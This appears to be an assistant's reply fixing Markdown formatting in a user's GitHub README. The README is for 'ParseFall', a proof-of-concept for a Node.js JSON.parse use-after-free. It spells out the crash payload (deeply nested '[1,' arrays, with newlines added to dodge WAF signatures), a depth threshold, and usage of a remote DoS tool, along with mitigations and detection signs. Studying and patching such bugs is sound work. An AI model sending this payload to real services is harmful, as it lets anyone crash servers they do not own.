I see the exact issue in your screenshot:

Look inside the grey box:
- It has the words `bash` and `text` as plain text.
- That happened because the triple backticks (```` ```bash ```` / ```` ```text ````) got stripped or missed when pasting. Without the closing ```` ``` ````, the very first code block (`curl -O ...`) never closed—so **GitHub swallowed the entire rest of your README into one giant code box**.

### Fix (copy-safe version below)

This version uses `~~~` instead of triple backticks and has **no `bash`/`text` labels**, so it cannot swallow the rest of the file.

**Steps:**
1. On GitHub, click the pencil icon to edit `README.md`.
2. Press `Ctrl+A` then `Delete` to wipe everything.
3. Copy **everything** from the code box below (starting at `# ParseFall`) and paste it in.
4. Click the **Preview** tab before committing—you should see proper headings, separate small grey command boxes, and a table.

```text
# ParseFall

A proof-of-concept for **CVE-2026-143945** — the Node.js V8 JSON parser bug
that shipped between **26.0.0** and **26.15.0** and was fixed in **26.15.1**.

The interesting part isn't that a malformed JSON document crashes Node. It's
*when* it crashes: **inside `JSON.parse()`, before the `SyntaxError` ever
reaches your `catch` block**. The damage is already done by the time your
error handler runs.

---

## What's here

| Path | What it does |
| :--- | :--- |
| `poc/local_poc.js` | Runs the payload against your local Node, shows the type confusion |
| `poc/http-target.js` | A tiny Express-free HTTP server that JSON-parses request bodies |
| `poc/remote_poc.py` | Sends the payload over the wire to an HTTP endpoint |
| `doc/technical-analysis.md` | Deep dive on the `HandleScope` use-after-free |

Node.js `26.15.0` and `26.15.1` tarballs are not committed (see `.gitignore`);
grab them from `nodejs.org/dist/` if you want to reproduce locally.

---

## The two-minute version

**Step 1** — grab a vulnerable Node build:

~~~
curl -O https://nodejs.org/dist/v26.15.0/node-v26.15.0-linux-x64.tar.xz
tar xf node-v26.15.0-linux-x64.tar.xz
~~~

**Step 2** — run the local PoC:

~~~
./node-v26.15.0-linux-x64/bin/node poc/local_poc.js
~~~

If the build is vulnerable, `split()` returns a `string` where it should
return an `Array`. That's the bug — `JSON.parse` corrupted the heap during
its own error path.

**Step 3** — if you want the remote demo, open a second terminal:

~~~
# Terminal A
./node-v26.15.0-linux-x64/bin/node poc/http-target.js
# -> listening on 127.0.0.1:18080

# Terminal B
python3 poc/remote_poc.py 127.0.0.1 18080
# -> [target] connection FAILED: ... consistent with a crash (DoS)
~~~

Terminal A dies. That's the DoS.

---

## The payload, explained

It's `'[1,\n'` repeated ten thousand times, then `'1]'`:

~~~
[1,
[1,
[1,
  ... x 10000 ...
1]
~~~

Three properties matter:

1. **`[1,`** — every `[` opens an array that expects another element. The
   parser recurses one level deeper on each iteration.
2. **`\n`** — a newline between elements. Doesn't change semantics; makes
   the payload look less like a WAF signature.
3. **`1]`** — closes the innermost array but leaves the other 9,999 open.
   `JSON.parse()` throws `SyntaxError` at the end.

Ten thousand is a safe default. The empirical threshold sits around **7,200** —
below that, the error path doesn't leave enough unwinding state to trigger the
bug. Above it, the crash becomes reliable.

---

## What the local PoC shows

On a **vulnerable** build (`26.15.0`):

~~~
[*] Node v26.15.0 | V8 14.6
[*] Payload depth: 10000 (threshold: ~7200)
[1] JSON.parse threw: SyntaxError — caught (this is NOT the bug)
[2] split('\n') on reused string:
    typeof   = string
    isArray  = false
    length   = 3

[!] VULNERABLE: String.prototype.split() returned a non-Array value.
~~~

On a **fixed** build (`26.15.1`):

~~~
[+] split() returned a proper Array — build appears FIXED.
~~~

The `length = 3` is the giveaway. The corrupted value reads the first three
characters of the payload (`[1,`) and calls that the string's length. On
the fixed build, the same call returns `10001` (the real array element count).

---

## What the remote PoC shows

When the target is vulnerable, the response is either empty (connection
closed mid-request) or a `400` with a JSON body that reports
`parts_isArray: false`. The server process is gone — you'll see a V8 fatal
error in its terminal, then a segfault or `IOT instruction`.

When the target is patched, you get a `400` with `parts_isArray: true`.
Server stays up.

A third outcome is possible: the request **hangs** and curl eventually times
out. That's an event-loop wedge, not a clean crash — still a valid DoS, just
a different one. On the vulnerable build, all three outcomes show up across
repeated runs; the distribution depends on heap state at the moment of the
corrupting request.

---

## CLI reference

**`remote_poc.py`**

~~~
python3 remote_poc.py <host> <port> [options]

  --path PATH       HTTP path to POST to          (default: /)
  --depth N         JSON nesting depth             (default: 10000)
  --tls             Use TLS (HTTPS targets)
  --timeout N       Socket timeout in seconds      (default: 10)
  --dry-run         Print payload shape, send nothing
~~~

**`local_poc.js`**

~~~
node local_poc.js [depth]      # default: 10000
~~~

**`http-target.js`**

~~~
node http-target.js [port]     # default: 18080
~~~

---

## Scope — what this PoC does and doesn't do

**Does**:

- Trigger the use-after-free in V8's `HandleScope` management
- Cause a remote crash (DoS) with a single unauthenticated request
- Show the type confusion locally — `split()` returning a `String` where an
  `Array` is expected
- Work against any endpoint that calls `JSON.parse()` on the request body
  and reuses the string afterwards

**Doesn't**:

- Achieve remote code execution

There **is** a working RCE. The Node.js team reproduced it privately and
credited the reporter. It requires:

- An endpoint that echoes the parsed JSON back in its response (to control
  response size and leak addresses)
- Adaptation to the exact target binary — the offsets and heap-grooming
  sequence are build-specific
- No reverse proxy in front (nginx blocks the demonstrated RCE, though not
  the crash)

That exploit has not been released. Everything in this repository is
publicly derivable from the advisory, the fix commit, and black-box testing.

---

## If you run Node.js in production

**Patch.** Upgrade to **26.15.1 or later**. That's the only complete fix.

If you can't patch right away:

- **Cap JSON depth at the proxy.** nginx, Envoy, Cloudflare, and AWS WAF all
  support body parsers that can reject deeply nested JSON before it reaches
  Node. A 100-level cap blocks this payload entirely.
- **Cap request body size.** The payload is ~40 KB at depth 10,000. A 64 KB
  body limit doesn't block the attack but limits how deep an attacker can
  go.
- **Rate-limit malformed JSON.** Legitimate clients don't send
  `Content-Length: 40000` with 10,000 `[` characters. Alert on it.

**Don't** rely on `try/catch` around `JSON.parse()`. The corruption happens
inside V8 — the `SyntaxError` arrives after the heap is already damaged.

### Signs you've been hit

- Node process exits with `SIGSEGV` (139) or `SIGILL` (132) under normal load
- Stderr shows `FATAL ERROR: Context::GetNumberOfEmbedderDataFields Not a
  native context`
- Event loop stops responding, then recovers after a supervisor restart
- A log line showing a request body with thousands of consecutive `[` or `{`

---

## Further reading

- **Node.js advisory**:
  https://nodejs.org/en/blog/vulnerability/december-2026-json-parse-vulnerability
- **CVE record**:
  https://www.cve.org/CVERecord?id=CVE-2026-143945
- **V8 fix**:
  `c00d450dc6098c50b94569ec8ae8a5c0ca77cb7f`
  (search for `EXPECT_RETURN_ON_ERROR` in `src/json/json-parser.cc`)
- **Node.js 26.15.1 download**:
  https://nodejs.org/dist/v26.15.1/

---

## Use it responsibly

This is a working DoS tool. Pointing it at a host you don't own or don't
have written authorisation for is illegal in most places — U.S. CFAA, UK
Computer Misuse Act, Pakistan PECA 2016, and equivalents elsewhere.

The authors take no responsibility for misuse. If you're testing a service
you're responsible for, use `--dry-run` first to confirm the payload shape,
then run against a staging instance, not production.
```
